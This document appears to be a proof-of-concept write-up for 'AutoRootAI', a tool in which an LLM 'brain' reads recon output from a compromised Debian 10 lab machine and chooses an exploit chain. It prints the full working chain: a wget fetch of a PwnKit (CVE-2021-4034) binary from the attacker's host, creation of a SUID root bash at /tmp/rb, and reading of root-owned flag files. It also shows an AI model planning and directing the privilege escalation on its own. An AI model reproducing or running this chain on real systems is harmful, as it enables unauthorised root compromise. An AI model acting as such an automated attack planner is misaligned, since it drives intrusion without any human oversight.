# AutoRootAI - Proof of Concept

**Target:** OffSec Proving Grounds (Debian 10)  
**Hostname:** `lab-pg-debian10-icmp-247-084`  
**Initial Access:** `www-data` (`uid=33`)  
**Result:** Automated privilege escalation to `euid=0(root)` and flag extraction  

---

## 🏗️ Attack Flow

1. **Target (`AutoRootAI` Rust binary)** runs recon (`SUID`, `SUDO`, `GROUPS`, `KERNEL`, `CREDS`, `TOOLBOX`).
2. Recon is POSTed to the **Kali brain** (`brain.py` on `:8888`) along with `ATTACKER_URL` and available tools.
3. **Groq LLM** analyzes the recon and returns a non-interactive `ACTION:` chain.
4. Target downloads the pre-hosted exploit from Kali (`/exploits/PwnKit`), runs it, and verifies root via stdout.
5. Target prints `[+] ROOT ACHIEVED!` and sends the result back to `/result`.

---

## 🖥️ Terminal Output (End-to-End Run)

```text
Running SUID check...
[SUID CHECK OUTPUT] /tmp/rb
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/fusermount
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/pkexec
/usr/bin/umount
/usr/bin/su 
/usr/bin/sudo
/usr/bin/chfn
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper

Running SUDO check...
[SUDO CHECK OUTPUT] 

Running GROUPS check...
[GROUPS CHECK OUTPUT] 

Running KERNEL check...
[KERNEL CHECK OUTPUT] Linux lab-pg-debian10-icmp-247-084 4.19.0-11-amd64 #1 SMP Debian 4.19.146-1 (2020-09-17) x86_64 GNU/Linux

Running CREDS check...
[CREDS CHECK OUTPUT] 

Running TOOLBOX check...
[TOOLBOX CHECK OUTPUT]
gcc: no
cc: no
g++: no
clang: no
make: no
cmake: no
python3: yes
python: yes
perl: yes
ruby: no
git: no
wget: yes
curl: no
nc: yes
ncat: no
socat: no
busybox: yes
bash: yes
sh: yes
tar: yes
base64: yes
awk: yes
sed: yes
sudo: yes
su: yes
openssl: yes
xxd: yes

[*] Sending recon to brain at http://192.168.45.232:8888
[*] Brain action: wget http://192.168.45.232:8888/exploits/PwnKit -O /tmp/PwnKit && chmod +x /tmp/PwnKit && (printf 'cp /bin/bash /tmp/rb\nchmod u+s /tmp/rb\nexit\n' | /tmp/PwnKit) && /tmp/rb -p -c 'id; cat /root/proof.txt /root/local.txt /home/*/local.txt 2>/dev/null'

[ACTION STDOUT]
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
e958c02eb1dccb61d57c1e46d28dda14
df5bd1e64acca1933d01c25d389512b7

[ACTION STDERR]
--2026-12-19 18:16:19--  http://192.168.45.232:8888/exploits/PwnKit
Connecting to 192.168.45.232:8888... connected.
HTTP request sent, awaiting response... 200 OK
Length: 18040 (18K) [application/octet-stream]
Saving to: '/tmp/PwnKit'

     0K .......... .......                                    100%  198K=0.09s

2026-12-19 18:16:19 (198 KB/s) - '/tmp/PwnKit' saved [18040/18040]

[+] ROOT ACHIEVED!
[*] own uid before=33 after=33
```

## 🔐 Root Shell & Flag Verification
Because a child process cannot change the parent shell's UID, the exploit leaves a SUID root bash at /tmp/rb. Launching it with -p preserves euid=0:

```text
www-data@lab-pg-debian10-icmp-247-084:/tmp$ /tmp/rb -p
rb-5.0# id
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
rb-5.0# cd /root
rb-5.0# ls
proof.txt  set-net.sh
rb-5.0# cat proof.txt
e958c02eb1dccb61d57c1e46d28dda14
```

## 📌 Notes
Exploit used: CVE-2021-4034 (PwnKit) via /usr/bin/pkexec.

Why the AI chose it: pkexec was SUID; gcc/git/internet were unavailable, but wget was present — so the brain used the pre-hosted static binary from Kali instead of trying to compile on target.

Root check logic: AutoRootAI checks the exploit's stdout for uid=0 / euid=0 rather than its own process UID.

Flag output: Both proof.txt (e958c02eb1dccb61d57c1e46d28dda14) and local.txt (df5bd1e64acca1933d01c25d389512b7) were captured automatically.
